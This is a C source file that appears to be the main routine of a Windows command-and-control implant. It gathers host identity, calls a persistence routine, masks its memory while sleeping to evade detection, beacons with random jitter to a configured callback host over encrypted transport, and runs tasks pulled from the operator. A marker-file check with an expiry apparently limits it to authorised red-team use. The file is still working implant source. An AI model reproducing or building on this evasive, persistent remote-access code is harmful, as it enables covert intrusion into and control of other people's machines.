#include "command.h"
#include "crypto.h"
#include "identity.h"
#include "persist.h"
#include "protocol.h"
#include "safety.h"
#include "session.h"
#include "sleep_mask.h"
#include "transport.h"
#include "config.h"

#include <windows.h>
#include <bcrypt.h>

#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>

#ifndef SLEEP_SECONDS
#define SLEEP_SECONDS 15U
#endif
#ifndef JITTER_PERCENT
#define JITTER_PERCENT 20U
#endif
#ifndef DORMANT_SLEEP_MS
#define DORMANT_SLEEP_MS 300000U
#endif

static bool marker_valid(void)
{
    return safety_validate(MARKER_PATH, MARKER_TOKEN,
                                 BUILT_UNIX, EXPIRES_UNIX);
}

static void dormant(agent_sleep_mask *mask)
{
    for (;;) {
        sleep_masked(mask, (DWORD)DORMANT_SLEEP_MS);
        if (marker_valid()) {
            return;
        }
    }
}

static uint32_t random_u32(void)
{
    uint32_t value = 0U;
    if (BCryptGenRandom(NULL, (PUCHAR)&value, sizeof(value),
                        BCRYPT_USE_SYSTEM_PREFERRED_RNG) < 0) {
        return 0U;
    }
    return value;
}

static DWORD jittered_sleep_ms(void)
{
    uint64_t base = (uint64_t)SLEEP_SECONDS * 1000ULL;
    uint64_t jitter = JITTER_PERCENT > 90U ? 90U : JITTER_PERCENT;
    uint64_t span;
    uint64_t value;
    uint64_t result;

    if (base == 0U) {
        base = 1000U;
    }
    span = (base * jitter) / 100ULL;
    value = (uint64_t)random_u32();
    result = base - span;
    if (span > 0U) {
        result += value % (span * 2ULL + 1ULL);
    }
    if (result < 250U) {
        result = 250U;
    }
    if (result > MAXDWORD) {
        result = MAXDWORD;
    }
    return (DWORD)result;
}

static bool agent_checkin(agent_transport *transport,
                          const agent_identity *identity,
                          uint8_t callback_uuid[UUID_SIZE],
                          uint8_t *frame,
                          size_t frame_capacity,
                          uint8_t *response,
                          size_t response_capacity)
{
    size_t frame_length = 0U;
    size_t response_length = 0U;
    return session_build_checkin(identity, frame, frame_capacity,
                                       &frame_length) &&
           transport_exchange(transport, PAYLOAD_UUID,
                                    frame, frame_length, response,
                                    response_capacity, &response_length) &&
           session_parse_checkin(response, response_length, callback_uuid);
}

static bool agent_poll(agent_transport *transport,
                       const uint8_t callback_uuid[UUID_SIZE],
                       agent_task tasks[MAX_TASKS],
                       size_t *task_count,
                       uint8_t *frame,
                       size_t frame_capacity,
                       uint8_t *response,
                       size_t response_capacity)
{
    size_t frame_length = 0U;
    size_t response_length = 0U;
    return session_build_task_request(frame, frame_capacity,
                                            &frame_length) &&
           transport_exchange(transport, callback_uuid,
                                    frame, frame_length, response,
                                    response_capacity, &response_length) &&
           session_parse_task_response(response, response_length,
                                             tasks, MAX_TASKS,
                                             task_count);
}

int WINAPI WinMain(HINSTANCE instance, HINSTANCE previous,
                   LPSTR command_line, int show_command)
{
    agent_identity identity;
    agent_crypto crypto;
    agent_transport transport;
    agent_sleep_mask sleep_mask;
    agent_task tasks[MAX_TASKS];
    uint8_t callback_uuid[UUID_SIZE];
    uint8_t *frame = NULL;
    uint8_t *response = NULL;
    size_t task_count = 0U;
    size_t index;
    bool crypto_ready = false;
    bool transport_ready = false;
    bool connected = false;

    (void)instance;
    (void)previous;
    (void)command_line;
    (void)show_command;
    ZeroMemory(&identity, sizeof(identity));
    ZeroMemory(&crypto, sizeof(crypto));
    ZeroMemory(&transport, sizeof(transport));
    ZeroMemory(&sleep_mask, sizeof(sleep_mask));
    ZeroMemory(tasks, sizeof(tasks));
    ZeroMemory(callback_uuid, sizeof(callback_uuid));

    if (!sleep_mask_init(&sleep_mask)) {
        sleep_mask.ready = false;
    }
    while (!identity_collect(&identity)) {
        sleep_masked(&sleep_mask, (DWORD)DORMANT_SLEEP_MS);
    }
    if (!marker_valid()) {
        dormant(&sleep_mask);
    }
    (void)persist_ensure();
    while (!crypto_init(&crypto, AES_KEY)) {
        sleep_masked(&sleep_mask, (DWORD)DORMANT_SLEEP_MS);
    }
    crypto_ready = true;
    frame = (uint8_t *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY,
                                 FRAME_CAPACITY);
    response = (uint8_t *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY,
                                    FRAME_CAPACITY);
    if (frame == NULL || response == NULL) {
        goto cleanup;
    }

    for (;;) {
        if (!marker_valid()) {
            if (transport_ready) {
                transport_destroy(&transport);
                transport_ready = false;
                connected = false;
            }
            dormant(&sleep_mask);
            (void)persist_ensure();
        }
        if (!transport_ready) {
            if (!transport_init(&transport, &crypto, CALLBACK_HOST,
                                      (INTERNET_PORT)CALLBACK_PORT,
                                      CALLBACK_PATH, USER_AGENT,
                                      CALLBACK_TLS != 0)) {
                sleep_masked(&sleep_mask, jittered_sleep_ms());
                continue;
            }
            transport_ready = true;
        }
        if (!connected) {
            if (!agent_checkin(&transport, &identity, callback_uuid,
                               frame, FRAME_CAPACITY,
                               response, FRAME_CAPACITY)) {
                transport_destroy(&transport);
                transport_ready = false;
                sleep_masked(&sleep_mask, jittered_sleep_ms());
                continue;
            }
            connected = true;
        }
        if (!agent_poll(&transport, callback_uuid, tasks, &task_count,
                        frame, FRAME_CAPACITY, response,
                        FRAME_CAPACITY)) {
            transport_destroy(&transport);
            transport_ready = false;
            connected = false;
            sleep_masked(&sleep_mask, jittered_sleep_ms());
            continue;
        }
        for (index = 0U; index < task_count; ++index) {
            if (!command_dispatch(&transport, callback_uuid, &tasks[index],
                                        frame, FRAME_CAPACITY, response,
                                        FRAME_CAPACITY)) {
                transport_destroy(&transport);
                transport_ready = false;
                connected = false;
                break;
            }
        }
        sleep_masked(&sleep_mask, jittered_sleep_ms());
    }

cleanup:
    if (transport_ready) {
        transport_destroy(&transport);
    }
    if (crypto_ready) {
        crypto_destroy(&crypto);
    }
    if (frame != NULL) {
        SecureZeroMemory(frame, FRAME_CAPACITY);
        HeapFree(GetProcessHeap(), 0U, frame);
    }
    if (response != NULL) {
        SecureZeroMemory(response, FRAME_CAPACITY);
        HeapFree(GetProcessHeap(), 0U, response);
    }
    sleep_mask_destroy(&sleep_mask);
    SecureZeroMemory(&identity, sizeof(identity));
    SecureZeroMemory(&crypto, sizeof(crypto));
    SecureZeroMemory(&transport, sizeof(transport));
    SecureZeroMemory(tasks, sizeof(tasks));
    SecureZeroMemory(callback_uuid, sizeof(callback_uuid));
    return 0;
}